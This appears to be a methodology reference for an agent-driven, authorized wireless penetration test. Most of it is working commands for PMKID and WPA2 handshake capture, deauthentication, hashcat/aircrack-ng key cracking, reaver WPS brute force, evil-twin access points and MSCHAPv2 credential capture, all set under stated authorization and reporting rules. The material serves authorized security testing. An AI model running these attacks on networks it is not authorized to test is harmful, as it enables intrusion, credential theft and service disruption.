# Wireless Methodology — Reference

> Depth ≥150 lines; content migrated from research/wireless.md. Case layout + output contract per CR-04/CR-01/CR-02/CR-05.
> MANDATORY PRECONDITION: written authorization over the target AP (own network, client approval, or lab). RF attacks are regulated in most jurisdictions — no authorization → STOP and report.

## Case Folder Contract (CR-04)

```bash
CASE=$(date +%Y%m%d)-<slug>          # e.g. 20260802-e01
mkdir -p work/$CASE/{evidence,scans,findings,report}
# MANDATORY output locations (fixed, do not change):
#   findings.json   → work/$CASE/findings/findings.json
#   evidence files  → work/$CASE/evidence/
#   scan outputs    → work/$CASE/scans/
#   scope.md        → work/$CASE/scope.md with target_ap: (ssid/bssid) + auth: (status/basis/evidence_of_auth)
# When the run ends, also copy findings.json to the run root (benchmark archive).
```

Target AP owner/client approval is required BEFORE monitor mode is enabled. No approval → no RF activity.

## Output Contract (CR-01/CR-02/CR-05)

- `findings.json` is a BARE JSON ARRAY at the root. Never wrap it: `{"findings": [...]}` → validator rejects (exit 1).
- Each finding is ONE object from `schemas/findings.schema.json`.
- `Unscored` → vector `""` (EMPTY) + baseScore `0.0`. Filled vector + Unscored = validator error.
- Scored → vector `"CVSS:4.0/..."` + baseScore + severity band.
- Scoring contract: (1) impact clear at discovery (verified weak-PSK crack) → score immediately; (2) inventory (open WPS, AP presence, handshake captured but uncracked) → Unscored; (3) reporting skill scores the rest at merge; (4) validator rule: Unscored = empty vector + 0.0.
- NEVER write the plaintext password into the report — hash + "weak password" note only.
- MANDATORY: `python3 skills/reporting/scripts/validate_findings.py work/$CASE/findings/findings.json` → exit 0 or the task is NOT complete.

## Tool Selection (with Fallbacks)

| Task | Tool | Why | Fallback |
|---|---|---|---|
| Monitor mode | airmon-ng | Manages conflicting services + creates `wlan0mon` | `iw dev <iface> set type monitor` |
| AP/client discovery | airodump-ng | AP list + channels + connected clients (STATION column) | `airodump-ng` alternatives: `kismet` |
| PMKID capture (PRIORITY) | hcxdumptool + hcxpcapngtool | Works with NO client, silent, one packet from AP | airodump-ng handshake capture (Step 4) |
| WPA2 handshake | airodump-ng + aireplay-ng | Forced handshake via bounded deauth | — |
| Crack, GPU | hashcat `-m 22000` | Fast; PMKID + handshake share format | aircrack-ng (CPU) |
| Crack, CPU | aircrack-ng | Kali default, no GPU | python brute (small space) |
| WPS | wash + reaver | PIN brute on old routers | manual WPS PIN list |
| Evil twin | airbase-ng + hostapd + captive portal | PSK uncrackable incl. WPA3 — social engineering | hostapd-wpe (enterprise) |

Order fixed by risk: PMKID → handshake → WPS → evil twin. PMKID = one packet from the AP, no deauth, no trace.

## Step-by-Step Commands

### Step 1 — Authorization, Hardware, Monitor Mode

```bash
# Authorization: target AP owner/client approval REQUIRED before continuing.
# Hardware: external adapter with monitor-mode chipset (e.g. alfa AWUS036ACH).
iwconfig                                    # see interfaces
sudo airmon-ng check kill                   # stop conflicting services (NetworkManager etc.)
sudo airmon-ng start wlan0                  # → wlan0mon created
iwconfig wlan0mon                           # verify Mode:Monitor — skip this and airodump returns empty
```

Expected output: `wlan0mon` present, `Mode:Monitor` confirmed. Record interface + chipset in evidence.

### Step 2 — Discovery

```bash
sudo airodump-ng wlan0mon --band abg -w work/$CASE/wifi --write-interval 1
# Pick target from output: BSSID, CHANNEL, ENC (WPA2), POWER. Lock the channel:
sudo airodump-ng wlan0mon -c <CHANNEL> --bssid <BSSID> -w work/$CASE/wifi-target
```

- Lock the channel (`-c`); channel hopping makes the target invisible.
- STATION column = connected clients.
- Expected output: `wifi-target-01.cap` captures + target AP info (BSSID, channel, ENC) in `scans/`.

### Step 3 — PMKID Capture (Priority — silent, no client needed)

```bash
sudo hcxdumptool -i wlan0mon --rds=1 -c <CHANNEL> -e <ESSID> -o work/$CASE/pmkid.pcapng
# Wait 1-5 min; the PMKID packet comes from the AP. No deauth.
hcxpcapngtool -o work/$CASE/hash.22000 work/$CASE/pmkid.pcapng
cat work/$CASE/hash.22000                  # WPA*01* line = PMKID captured
```

Expected output: `hash.22000` containing a `WPA*01*` line → evidence file for the finding.

### Step 4 — Handshake Capture (only if PMKID failed)

```bash
# Bounded, purpose-driven deauth: -0 5 = 5 packets. -0 0 = infinite = DoS + legal risk.
sudo aireplay-ng -0 5 -a <BSSID> -c <CLIENT_MAC> wlan0mon
# Watch airodump for "WPA handshake: <BSSID>" — usually within 1-2 attempts.
```

Expected output: `WPA handshake: <BSSID>` line in airodump-ng + the `.cap` containing the 4-way handshake.

### Step 5 — Crack

```bash
hashcat -m 22000 work/$CASE/hash.22000 /usr/share/wordlists/rockyou.txt --show
aircrack-ng -w /usr/share/wordlists/rockyou.txt work/$CASE/wifi-target-01.cap
# Strong PSK → mask/rule attack; rockyou-only fails:
hashcat -m 22000 work/$CASE/hash.22000 -a 3 '?u?l?l?l?l?d?d?d'
```

- PMKID + handshake share mode 22000.
- Success signals: hashcat `[STATUS] Cracked` / aircrack `KEY FOUND!`.
- Expected output: cracked hash line → `hashcat --show` output saved as evidence. Never the plaintext password in the report.

### Step 6 — WPS (old routers) / Evil Twin (last resort)

```bash
sudo wash -i wlan0mon
sudo reaver -i wlan0mon -b <BSSID> -c <CHANNEL> -vv -t 10 -d 5
# Evil twin — authorized + explicitly approved ONLY; document the deauth noise:
sudo airbase-ng -e "<ESSID>" -c <CHANNEL> wlan0mon &
```

- Reaver: slow (`-t 10 -d 5`) — unlimited runs lock the router PIN (report lockout risk).
- Evil twin: fake AP + captive portal (dnsmasq + hostapd + apache) or handshake capture when the client "logs in". WPA3: SAE has no offline crack — evil twin/dragonblood downgrade is the only path.

### Step 7 — Evidence and Normalize

```bash
cp work/$CASE/hash.22000 work/$CASE/pmkid.pcapng work/$CASE/evidence/ 2>/dev/null
sha256sum work/$CASE/evidence/hash.22000 work/$CASE/evidence/*.cap work/$CASE/evidence/*.pcapng > work/$CASE/evidence/sha256.txt
python3 skills/wireless/scripts/normalize_wireless.py work/$CASE/hash.22000 --target "<SSID>" > work/$CASE/findings/findings.json
python3 skills/reporting/scripts/validate_findings.py work/$CASE/findings/findings.json   # exit 0 required
```

## WPA3 / 802.1X Enterprise (Step 2c depth)

Read the airodump ENC column first: WPA3 → SAE; OWE = "Enhanced Open" (PMF mandatory); WPA2-Enterprise → EAP. The vector set differs per ENC — running PMKID/handshake tools on the wrong one wastes hours.

- WPA3 (SAE): dragonfly (SAE) handshake is dictionary-attack resistant — NO offline crack, no PMKID. Correct approach: evil twin + captive portal to steal the user's PSK (social engineering). Written AP-owner consent + SSID/BSSID + time window required; without it STOP.
- WPA2-Enterprise (802.1X): the handshake carries no PMKID; the vector is credential capture, not offline cracking:
  - Evil twin + hostapd-mana with EAP downgrade → force PEAP/MSCHAPv2 → capture username + MSCHAPv2 challenge/response.
  - Crack MSCHAPv2 offline: `asleap -C <challenge> -R <response> -W rockyou.txt` (or `-f <ntpasswd dump>`); john `--format=netntlmv2` for NTLMv2 hashes.
  - Deauth of an authenticated client leaks the username/domain in the airodump STATION line (info only — then the evil-twin path needs approval).
- OWE: no PMKID/handshake vector — report "no offline attack vector; test via evil twin with consent" or skip.
- Authorization: evil twin is a DoS-like disruption (users attach to the fake AP) — written approval with SSID/BSSID + time window; bounded deauth (`-0 5`); no touching out-of-scope devices.

Finding: "Enterprise credential exposure via evil twin" (CWE-294/300) — approved tests only; plaintext credentials NEVER in findings/report (hash + weak note).

## Edge Cases

- **No PMKID from AP**: router doesn't support it (older/firmware) — fall to handshake; check `hcxpcapngtool` output for other hash types (EAPOL).
- **No clients on AP**: handshake impossible without a client — PMKID is the only silent path; if both fail, WPS or evil twin remain, or report "not testable".
- **Monitor mode not working**: `airmon-ng check kill` missed a service; verify `iwconfig wlan0mon` shows `Mode:Monitor`, restart interface, or use `iw` directly. Skip this and airodump returns empty.
- **Channel hopping**: target invisible — always lock `-c <CHANNEL>`; re-check the channel if the AP changes it (auto-channel APs).
- **Router PIN lockout from reaver**: unlimited runs brick the PIN — keep `-t 10 -d 5` and report the lockout risk; stop on repeated timeouts.
- **WPA3-only network**: no offline crack (SAE) — do NOT waste hours on hashcat; switch to evil twin/dragonblood downgrade, or report "no direct crack possible".
- **Weak signal / interference**: target AP drops — move antenna, use `--band abg` both bands, reduce distance; deauth won't fix RF range.
- **Uncrackable strong PSK**: rockyou + mask fails — run rules (`-r rockyou.rule`) once, then stop and report "strong password" (weakness is not present; do not force).

## Pitfalls

| Pitfall | Result | Avoidance |
|---|---|---|
| Unverified monitor mode | airodump returns empty, hours lost | `iwconfig wlan0mon` every time |
| Channel hopping | Target AP invisible | Lock `-c <CHANNEL>` |
| Handshake before PMKID | Unnecessary deauth noise | PMKID first — silent |
| Infinite deauth (`-0 0`) | Network DoS, legal risk | `-0 5`, purpose-driven |
| Unlimited reaver | Router PIN lockout | `-t 10 -d 5`; report lockout risk |
| rockyou only | Strong PSK never cracks | Mask/rule attack |
| WPA2 methods on WPA3 | Wasted time, wrong "uncrackable" result | SAE has no offline crack; evil twin/downgrade |
| No evidence | No hash + capture for the report | hash.22000 + captures in case folder |
| Plaintext password in report | Security breach (report gets distributed) | Hash + "weak password" note only |

## References

- Aircrack-ng wiki: PMKID, WPS, evil twin (docs.aircrack-ng.org)
- hashcat wiki: mode 22000 (PMKID + handshake)
- Dragonblood attack (VANHOEF & RONEN, 2019) — WPA3 downgrade
- MITRE ATT&CK: T1462 (WiFi credential theft), T1463 (evil twin)
- Research source: `research/wireless.md` (§1 vector comparison, §2 step-by-step, §4 pitfalls)
